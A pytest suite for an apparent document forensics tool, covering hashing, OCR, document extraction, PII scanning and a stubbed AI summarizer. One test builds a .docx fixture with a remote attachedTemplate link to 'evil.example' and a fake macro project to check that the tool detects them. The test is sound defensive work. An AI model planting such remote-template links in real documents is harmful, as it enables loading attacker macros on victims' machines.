import hashlib
import zipfile

import pytest

from conftest import FIX, out_path, run


def test_hashes_match_hashlib(client):
    d = run(client, "forensics.hash", ["doc.pdf", "doc.pdf"])["data"]
    data = (FIX / "doc.pdf").read_bytes()
    assert d["files"][0]["sha256"] == hashlib.sha256(data).hexdigest()
    assert d["files"][0]["md5"] == hashlib.md5(data).hexdigest()
    assert d["duplicates"] == [["doc.pdf", "doc.pdf"]]
    v = run(client, "forensics.verify_integrity", ["doc.pdf"], {"expected_sha256": hashlib.sha256(data).hexdigest()})["data"]
    assert v["verified"] is True


def test_extension_mismatch_and_report(client):
    import shutil
    shutil.copyfile(FIX / "photo.jpg", FIX / "invoice.pdf.png")
    r = run(client, "forensics.analyze", ["invoice.pdf.png"])
    d = r["data"]
    assert d["file"]["extension_matches"] is False
    assert any("does not match" in o["observation"] for o in d["observations"])
    assert any("editor" in o["observation"] for o in d["observations"])  # Photoshop software tag
    assert "do not on their own prove" in d["limitations"]
    assert {o["format"] for o in r["outputs"]} == {"pdf", "json"}


def test_macro_and_external_detection(client):
    with zipfile.ZipFile(FIX / "doc.docx") as zin, zipfile.ZipFile(FIX / "macro.docx", "w") as zout:
        for i in zin.infolist():
            data = zin.read(i.filename)
            if i.filename == "word/_rels/document.xml.rels":
                data = data.replace(b"</Relationships>", b'<Relationship Id="rX" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://evil.example/t.dotm" TargetMode="External"/></Relationships>')
            zout.writestr(i, data)
        zout.writestr("word/vbaProject.bin", b"fake")
    d = run(client, "forensics.analyze", ["macro.docx"])["data"]
    sev = {o["observation"]: o.get("severity") for o in d["observations"]}
    assert any("macros" in k and v == "high" for k, v in sev.items())
    assert d["embedded_content"]["external_relationships"] == ["http://evil.example/t.dotm"]


def test_duplicates_perceptual(client):
    from PIL import Image
    Image.open(FIX / "photo.jpg").save(FIX / "photo-recompressed.jpg", quality=60)
    d = run(client, "forensics.duplicates", ["photo.jpg", "photo-recompressed.jpg", "logo.png"])["data"]
    assert d["visually_similar_images"] and not d["exact_duplicates"]


def test_document_inspect(client):
    x = run(client, "document.inspect", ["book.xlsx"])["data"]
    assert x["hidden_sheets"] == ["Secret"]
    p = run(client, "document.inspect", ["deck.pptx"])["data"]
    assert p["hidden_slides"] == [2] and p["slide_count"] == 3
    d = run(client, "document.inspect", ["doc.docx"])["data"]
    assert d["tables"] == 1 and d["headings"] == ["Agreement"]


def test_document_extractions(client):
    assert "Acme Ltd" in out_path(run(client, "document.extract_text", ["doc.docx"])).read_text()
    from openpyxl import load_workbook
    wb = load_workbook(out_path(run(client, "document.extract_tables", ["doc.docx"])))
    assert wb.worksheets[0]["A1"].value == "A"
    with zipfile.ZipFile(out_path(run(client, "document.extract_sheets", ["book.xlsx"]))) as z:
        assert set(z.namelist()) == {"Data.csv", "Secret.csv"}
    from pptx import Presentation
    res = run(client, "document.extract_slides", ["deck.pptx"], {"slides": "1,3"})
    assert len(Presentation(out_path(res)).slides) == 2
    with zipfile.ZipFile(out_path(run(client, "document.slides_to_images", ["deck.pptx"], {"dpi": 72}))) as z:
        assert len(z.namelist()) >= 2  # LibreOffice omits hidden slides from export
    assert run(client, "document.extract_images", ["doc.docx"], expect_ok=False)["error"]["code"] == "invalid_input"


def test_document_compare(client):
    from openpyxl import load_workbook
    wb = load_workbook(FIX / "book.xlsx")
    wb["Data"]["B2"] = 42
    wb.save(FIX / "book2.xlsx")
    d = run(client, "document.compare", ["book.xlsx", "book2.xlsx"])["data"]
    assert d["structure"]["cell_changes"] == [{"sheet": "Data", "cell": "B2", "a": "1", "b": "42"}]


def test_ocr_image_and_pdf(client):
    from PIL import Image, ImageDraw, ImageFont
    im = Image.new("RGB", (1400, 300), "white")
    font = ImageFont.truetype("DejaVuSans.ttf", 64)
    ImageDraw.Draw(im).text((40, 100), "TrustData MetaStudio 2024", font=font, fill="black")
    im.save(FIX / "scan.png")
    r = run(client, "ocr.image", ["scan.png"], {"searchable_pdf": True})
    assert "TrustData" in r["data"]["preview"] and r["data"]["mean_confidence"] > 60
    # scanned PDF (image only) -> searchable
    import pymupdf
    doc = pymupdf.open()
    p = doc.new_page(width=700, height=150)
    p.insert_image(p.rect, filename=str(FIX / "scan.png"))
    doc.save(FIX / "scanned.pdf")
    assert not pymupdf.open(FIX / "scanned.pdf")[0].get_text().strip()
    res = run(client, "ocr.pdf", ["scanned.pdf"])
    assert "MetaStudio" in pymupdf.open(out_path(res))[0].get_text()
    bad = run(client, "ocr.image", ["scan.png"], {"language": "xxx"}, expect_ok=False)
    assert bad["error"]["code"] == "invalid_input"


def test_local_entities_and_pii(client):
    d = run(client, "ai.entities", ["doc.pdf"])["data"]
    assert any(e["value"] == "john.smith@example.com" for e in d["entities"]["email"])
    assert any("1,250.00" in e["value"] for e in d["entities"]["amount"])
    s = run(client, "ai.sensitive_scan", ["doc.pdf"])["data"]
    assert s["risk_level"] in ("low", "medium", "high") and "•" in s["findings"]["email"][0]["value"]


def test_ai_not_configured_is_explicit(client):
    r = run(client, "ai.summarize", ["doc.pdf"], expect_ok=False)
    assert r["error"]["code"] == "not_configured"


def test_ai_provider_contract(client, monkeypatch):
    """With a stub provider, verify prompts carry page markers and outputs are saved (no network)."""
    from app.ops import ai
    seen = {}

    class Stub(ai.Provider):
        name = "stub"

        def complete(self, system, prompt, max_tokens=1000):
            seen["prompt"], seen["system"] = prompt, system
            return ai.AIResult("## Summary\nInvoice for $1,250.00 (p. 1)", "stub-model", 10, 5, "stub")

    monkeypatch.setattr(ai, "get_provider", lambda params=None: Stub())
    r = run(client, "ai.summarize", ["doc.pdf"])
    assert "[Page 5]" in seen["prompt"] and "cite pages" in seen["system"]
    assert out_path(r).read_text().startswith("## Summary") and r["data"]["ai"]["model"] == "stub-model"
    q = run(client, "ai.ask", ["doc.pdf"], {"question": "What is the total?"})
    assert "Question: What is the total?" in seen["prompt"]
    assert run(client, "ai.ask", ["doc.pdf"], {"question": ""}, expect_ok=False)["error"]["code"] == "invalid_input"
